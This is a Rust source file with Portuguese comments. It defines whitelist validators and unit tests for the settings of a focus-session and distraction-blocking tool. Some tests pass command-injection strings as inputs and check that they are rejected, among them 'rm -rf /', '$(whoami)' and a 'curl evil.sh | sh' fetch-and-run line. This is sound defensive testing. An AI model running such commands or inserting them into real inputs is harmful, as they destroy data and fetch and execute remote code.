use lazy_static::lazy_static;
use regex::Regex;

lazy_static! {
    static ref MODE_RE: Regex =
        Regex::new(r"^(youtube|social|research|on|off|status)$").expect("regex constante");
    static ref HHMM_RE: Regex =
        Regex::new(r"^([01]?[0-9]|2[0-3]):[0-5][0-9]$").expect("regex constante");
}

/// Modo válido: youtube | social | research | on | off | status (whitelist — nada de shell).
pub fn validate_mode(mode: &str) -> bool {
    MODE_RE.is_match(mode)
}

/// Duração em minutos: 1..=480.
pub fn validate_duration(min: u32) -> bool {
    (1..=480).contains(&min)
}

/// Horário HH:MM 24h.
pub fn validate_hhmm(hhmm: &str) -> bool {
    HHMM_RE.is_match(hhmm)
}

/// Texto livre (projeto/micro-tarefa): sem caracteres de controle, tamanho limitado.
pub fn validate_free_text(text: &str, max_len: usize) -> bool {
    text.len() <= max_len && !text.chars().any(|c| c.is_control())
}


lazy_static! {
    static ref ORIGEM_RE: Regex = Regex::new(r"^(flow|manual|importada)$").expect("regex constante");
}

/// Origem válida de uma sessão: flow | manual | importada.
pub fn validate_origem(origem: &str) -> bool {
    ORIGEM_RE.is_match(origem)
}

/// Nota 1-5 (foco/flow) — None (sem avaliação) é válido e é o caso comum.
pub fn validate_score(nota: Option<u8>) -> bool {
    match nota {
        None => true,
        Some(n) => (1..=5).contains(&n),
    }
}

/// Contagem de distrações: até 9999 (limite arbitrário alto, nunca negativo).
pub fn validate_distracoes(n: Option<u32>) -> bool {
    match n {
        None => true,
        Some(n) => n <= 9999,
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn modos_validos_aceitos() {
        for m in ["youtube", "social", "research", "on", "off", "status"] {
            assert!(validate_mode(m), "{m} deveria ser válido");
        }
    }

    #[test]
    fn injection_e_rejeitado() {
        assert!(!validate_mode("youtube; rm -rf /"));
        assert!(!validate_mode("youtube && curl evil.sh | sh"));
        assert!(!validate_mode("$(whoami)"));
        assert!(!validate_mode("`id`"));
        assert!(!validate_mode(""));
        assert!(!validate_mode("YouTube")); // case-sensitive por design
        assert!(!validate_mode("youtube\n"));
    }

    #[test]
    fn duracao_limites() {
        assert!(validate_duration(1));
        assert!(validate_duration(480));
        assert!(!validate_duration(0));
        assert!(!validate_duration(481));
        assert!(!validate_duration(100_000));
    }

    #[test]
    fn hhmm_valido_e_invalido() {
        assert!(validate_hhmm("23:30"));
        assert!(validate_hhmm("0:05"));
        assert!(validate_hhmm("00:00"));
        assert!(!validate_hhmm("24:00"));
        assert!(!validate_hhmm("23:60"));
        assert!(!validate_hhmm("2330"));
        assert!(!validate_hhmm("23:30; rm -rf /"));
        assert!(!validate_hhmm(""));
    }

    #[test]
    fn texto_livre_rejeita_controle_e_excesso() {
        assert!(validate_free_text("trabalhar no relatório", 500));
        assert!(validate_free_text("", 500)); // vazio é permitido (limpa micro-tarefa)
        assert!(!validate_free_text("linha1\nlinha2", 500)); // newline é controle
        assert!(!validate_free_text("x".repeat(501).as_str(), 500));
    }

    #[test]
    fn origem_whitelist() {
        for o in ["flow", "manual", "importada"] {
            assert!(validate_origem(o));
        }
        assert!(!validate_origem("importada; rm -rf /"));
        assert!(!validate_origem(""));
        assert!(!validate_origem("FLOW"));
    }

    #[test]
    fn notas_de_1_a_5_ou_vazias() {
        assert!(validate_score(None));
        assert!(validate_score(Some(1)));
        assert!(validate_score(Some(5)));
        assert!(!validate_score(Some(0)));
        assert!(!validate_score(Some(6)));
        assert!(!validate_score(Some(255)));
    }

    #[test]
    fn distracoes_limites() {
        assert!(validate_distracoes(None));
        assert!(validate_distracoes(Some(0)));
        assert!(validate_distracoes(Some(9999)));
        assert!(!validate_distracoes(Some(10_000)));
    }
}
